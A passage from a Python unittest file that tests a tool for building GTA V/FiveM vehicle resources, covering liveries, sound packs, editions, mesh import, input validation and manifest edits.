        run("vehicle", "livery", car, self.dir / "sheet.png", "--picture", self.dir / "car.jpg", code=2)
        self.assertFalse(run("vehicle", "model", car, code=0).get("liveries"), "a wrong option is found before the car is changed")
        drawn = []
        with mock.patch.object(convert.blend, "run", lambda job, args, **_: drawn.append(Path(args["picture"]).name)):
            r = run("vehicle", "livery", car, self.dir / "sheet.png", self.dir / "sheet.png", "--texture", 512, "--picture", self.dir / "car.png", code=0)
        self.assertEqual((sorted(r["added"]), r["liveries"]), (["abc_cop_sign_1", "abc_cop_sign_2"], 2))
        self.assertEqual(drawn, ["car_1.png", "car_2.png"], "a picture of every livery")
        after = run("vehicle", "model", car, code=0)
        self.assertEqual((after["triangles"], after["bones"], after["liveries"]), (before["triangles"], before["bones"], 2))
        self.assertIn("FLAG_HAS_LIVERY", (car / "data/vehicles.meta").read_text("utf-8"))
        self.assertEqual(run("vehicle", "check", car, code=0)["findings"], [])

    def test_force_leaves_nothing_of_the_earlier_version(self):
        car = self.copy()
        self.assertTrue((car / "data/carcols.meta").is_file())
        shutil.copytree(self.car / "stream", self.dir / "source")
        r = run("vehicle", "new", "abc_cop", self.dir / "source/abc_cop.yft", "--like", "sultan", "--out", car.parent, "--force", code=0)
        self.assertIn("data/carcols.meta", str(r["notes"]))
        self.assertFalse((car / "data/carcols.meta").exists())
        self.assertEqual(run("vehicle", "check", car, code=0)["findings"], [])

    def test_a_single_player_pack_becomes_a_resource(self):
        r = run("vehicle", "new", "srt", single_player(self.dir / "mod", self.car), "--out", self.dir / "resources", code=0)
        car = self.dir / "resources/srt"
        self.assertEqual(r["vehicle"]["label"], "Viper SRT")
        self.assertEqual({p.name for p in (car / "stream").iterdir()}, {"srt.yft", "srt_hi.yft", "srt.ytd", "srt_wing.yft"})
        fleet = Fleet([Resource(car)])
        self.assertGreater(fleet.kits[0].id, 999)
        self.assertIn("Big Wing", (car / "client/names.lua").read_text("utf-8"))
        self.assertIn("sounds like bullet", dumps(r["notes"]))
        self.assertEqual(run("vehicle", "check", car, code=0)["findings"], [])
        self.assertEqual(json.loads(dumps(run("vehicle", "handling", car, "mass", code=0)))["fields"]["fMass"]["value"], "1500.0")

    def test_its_own_engine_sound_comes_along(self):
        sys.path.insert(0, str(FIXTURES / "assets"))
        from files import rpf

        sounds = {
            "viper_game.dat151.rel": b"rel" + struct.pack("<I", joaat("viper")),
            "viper_sounds.dat54.rel": b"rel",
            "sfx": {"dlc_viper.rpf": rpf({"viper.awc": b"ADAT", "viper_npc.awc": b"ADAT"})},
        }
        r = run("vehicle", "new", "srt", single_player(self.dir / "mod", self.car, sounds), "--out", self.dir / "resources", code=0)
        car = self.dir / "resources/srt"
        self.assertEqual(r["vehicle"]["sound"], "viper")
        self.assertEqual(
            {p.relative_to(car / "audio").as_posix() for p in (car / "audio").rglob("*") if p.is_file()},
            {"viper_game.dat151.rel", "viper_sounds.dat54.rel", "sfx/dlc_viper/viper.awc", "sfx/dlc_viper/viper_npc.awc"},
        )
        text = (car / "fxmanifest.lua").read_text("utf-8")
        for line in (
            "data_file 'AUDIO_GAMEDATA' 'audio/viper_game.dat'",
            "data_file 'AUDIO_SOUNDDATA' 'audio/viper_sounds.dat'",
            "data_file 'AUDIO_WAVEPACK' 'audio/sfx/dlc_viper'",
        ):
            self.assertEqual(text.count(line), 1, text)
        self.assertNotIn("VEHICLE-AUDIO", {f["rule"] for f in run("vehicle", "check", car, code=0)["findings"]})

    def test_both_editions(self):
        r = run(
            "vehicle",
            "new",
            "abc_both",
            self.car / "stream/abc_cop.yft",
            "--like",
            "police3",
            "--edition",
            "both",
            "--out",
            self.dir / "resources",
            code=0,
        )
        car = self.dir / "resources/abc_both"
        self.assertEqual(
            {p.name for p in (car / "stream").iterdir()}, {p.name for p in (car / "stream_enhanced").iterdir() if p.suffix != ".json"}, r
        )
        self.assertEqual([f for f in run("check", car, "--edition", "both", code=0)["findings"] if f["level"] != "info"], [])

    def test_enhanced_files_become_legacy(self):
        run(
            "vehicle", "new", "abc_both", self.car / "stream/abc_cop.yft", "--like", "police3", "--edition", "both", "--out", self.dir / "one", code=0
        )
        shutil.copytree(self.dir / "one/abc_both/stream_enhanced", self.dir / "files")
        run("vehicle", "new", "abc_back", self.dir / "files", "--like", "police3", "--out", self.dir / "two", code=0)
        self.assertEqual(run("vehicle", "check", self.dir / "two/abc_back", code=0)["findings"], [])

    def test_a_mesh_of_plain_boxes(self):
        """Not a car, but every object is named: parts go where their names say."""
        names = {
            "Body": ((-1, -2.2, 0.3), (1, 2.2, 1.2)),
            "Door_FL": ((-1.02, 0, 0.4), (-1, 1, 1.1)),
            "Hood": ((-0.8, 1.2, 1.2), (0.8, 2.2, 1.25)),
            "siren1": ((-0.4, 0, 1.2), (-0.2, 0.1, 1.3)),
            "siren2": ((0.2, 0, 1.2), (0.4, 0.1, 1.3)),
            "extra_3": ((-0.5, -2.3, 0.5), (0.5, -2.2, 0.6)),
            **{
                f"Wheel_{n}": ((x - 0.1, y - 0.33, 0), (x + 0.1, y + 0.33, 0.66))
                for n, x, y in (("FL", -0.9, 1.4), ("FR", 0.9, 1.4), ("RL", -0.9, -1.4), ("RR", 0.9, -1.4))
            },
        }
        lines, count = [], 0
        for name, (a, b) in names.items():
            corners = [(x, z, -y) for x in (a[0], b[0]) for y in (a[1], b[1]) for z in (a[2], b[2])]  # obj has Y up
            lines += [f"o {name}", *(f"v {x} {y} {z}" for x, y, z in corners)]
            lines += [
                "f " + " ".join(str(count + i) for i in f)
                for f in ((1, 2, 4, 3), (5, 7, 8, 6), (1, 5, 6, 2), (3, 4, 8, 7), (1, 3, 7, 5), (2, 6, 8, 4))
            ]
            count += 8
        mesh = self.dir / "box.obj"
        mesh.write_text("\n".join(lines) + "\n", "utf-8")
        r = run("vehicle", "model", mesh, code=0)
        self.assertFalse(r["written"])
        for part in ("door_dside_f", "bonnet", "siren1", "siren2", "extra_3", "wheel_lf", "wheel_rr"):
            self.assertIn(part, r["parts"])
        run("vehicle", "new", "abc_box", mesh, code=2)
        run("vehicle", "new", "abc_box", mesh, "--like", "police3", "--out", self.dir / "resources", code=0)
        r = run("vehicle", "siren", self.dir / "resources/abc_box", "--pattern", "triple", "--colors", "red,blue", code=0)
        self.assertEqual({k: v.split()[1] for k, v in r["lamps"].items()}, {"siren1": "red", "siren2": "blue"})
        self.assertEqual(run("vehicle", "check", self.dir / "resources/abc_box", code=0)["errors"], 0)

    def test_neighbours_of_a_model_file_stay_where_they_are(self):
        """A .yft out of a folder with many cars took every file of that folder along."""
        folder = self.dir / "game"
        shutil.copytree(self.car / "stream", folder)
        for name in ("abc_cop_wing.yft", "abc_cop2.yft", "other.yft", "other.ytd", "vehshare.ytd"):
            shutil.copy(folder / "abc_cop.yft", folder / name)
        r = run("vehicle", "new", "abc_mine", folder / "abc_cop.yft", "--like", "police3", "--out", self.dir / "resources", code=0)
        self.assertEqual(
            {p.name for p in (self.dir / "resources/abc_mine/stream").rglob("*.y*")}, {"abc_mine.yft", "abc_mine_hi.yft", "abc_mine.ytd", "abc_cop_wing.yft"}
        )
        self.assertIn("4 other files", dumps(r["notes"]))

    def test_only_the_sounds_of_the_car_come_along(self):
        sys.path.insert(0, str(FIXTURES / "assets"))
        from files import rpf

        sounds = {
            "viper_game.dat151.rel": b"rel" + struct.pack("<I", joaat("viper")),
            "viper_sounds.dat54.rel": b"rel" + struct.pack("<I", joaat("dlc_street/v10")),
            "truck_game.dat151.rel": b"rel" + struct.pack("<I", joaat("truck")),
            "truck_sounds.dat54.rel": b"rel",
            "sfx": {"dlc_street.rpf": rpf({"v10.awc": b"ADAT", "horn.awc": b"ADAT"})},
        }
        source = single_player(self.dir / "mod", self.car, sounds)
        r = run("vehicle", "new", "srt", source, "--out", self.dir / "resources", code=0)
        audio = self.dir / "resources/srt/audio"
        self.assertEqual(
            {p.relative_to(audio).as_posix() for p in audio.rglob("*") if p.is_file()},
            {"viper_game.dat151.rel", "viper_sounds.dat54.rel", "sfx/dlc_street/v10.awc"},
        )
        self.assertIn("3 sound files", dumps(r["notes"]))
        self.assertIn("'audio/sfx/dlc_street'", (self.dir / "resources/srt/fxmanifest.lua").read_text("utf-8"))
        run("vehicle", "new", "srt", source, "--out", self.dir / "resources", "--all-audio", "--force", code=0)
        self.assertEqual(sum(p.is_file() for p in audio.rglob("*")), 6)

    def test_new_with_bad_input(self):
        empty = self.dir / "empty"
        empty.mkdir()
        self.dir.joinpath("bad.yft").write_bytes(b"not a model")
        yft = self.car / "stream/abc_cop.yft"
        for argv, word in (
            (["adder"], "name"),
            (["My Car"], "name"),
            ([], "name"),
            (["abc_x", self.dir / "no.glb"], "path"),
            (["abc_x", yft, "--like", "sultn"], "sultan"),
            (["abc_x", empty], ".yft"),
            (["abc_x", self.dir / "bad.yft", "--like", "sultan"], ""),
            (["abc_x", yft, "--like", "sultan", "--class", "fast"], "sport"),
            (["abc_x", yft, "--like", "sultan", "--set", "fMas=1"], "fMass"),
        ):
            r = run("vehicle", "new", *argv, "--out", self.dir / "out", code=2)
            self.assertIn(word, r["error"] + " " + r["fix"], argv)
            self.assertFalse((self.dir / "out").exists() and any((self.dir / "out").iterdir()), argv)

    def test_an_existing_folder_is_kept(self):
        car = self.copy()
        run("vehicle", "new", "abc_cop", self.car / "stream/abc_cop.yft", "--like", "police3", "--out", self.dir / "resources", code=2)
        self.assertTrue((car / "stream/abc_cop.yft").is_file())


class Edits(Cars):
    def test_a_meta_is_declared_once(self):
        folder = self.car(
            "abc_car",
            manifest="files { 'data/vehicles.meta', 'data/handling.meta', 'data/carvariations.meta' }\n"
            "data_file 'VEHICLE_METADATA_FILE' 'data/vehicles.meta'",
        )
        self.write("resources/abc_car/data/carcols.meta", metas.document("CVehicleModelInfoVarGlobal", {"Kits": []}))
        edit.declare(Resource(folder), "carcols", "data/carcols.meta")
        text = (folder / "fxmanifest.lua").read_text("utf-8")
        self.assertEqual((text.count("file 'data/carcols.meta'"), text.count("data_file 'CARCOLS_FILE' 'data/carcols.meta'")), (1, 1))
        manifest = folder / "fxmanifest.lua"
        manifest.write_bytes(manifest.read_bytes().replace(b"\n", b"\r\n"))
        edit.declare(Resource(folder), "carvariations", "data/carvariations.meta")
        self.assertNotIn(b"\n", manifest.read_bytes().replace(b"\r\n", b""), "the line ends of the file stay")
        self.assertEqual((folder / "fxmanifest.lua").read_text("utf-8").count("'data/carvariations.meta'"), 2)


if __name__ == "__main__":
    unittest.main()
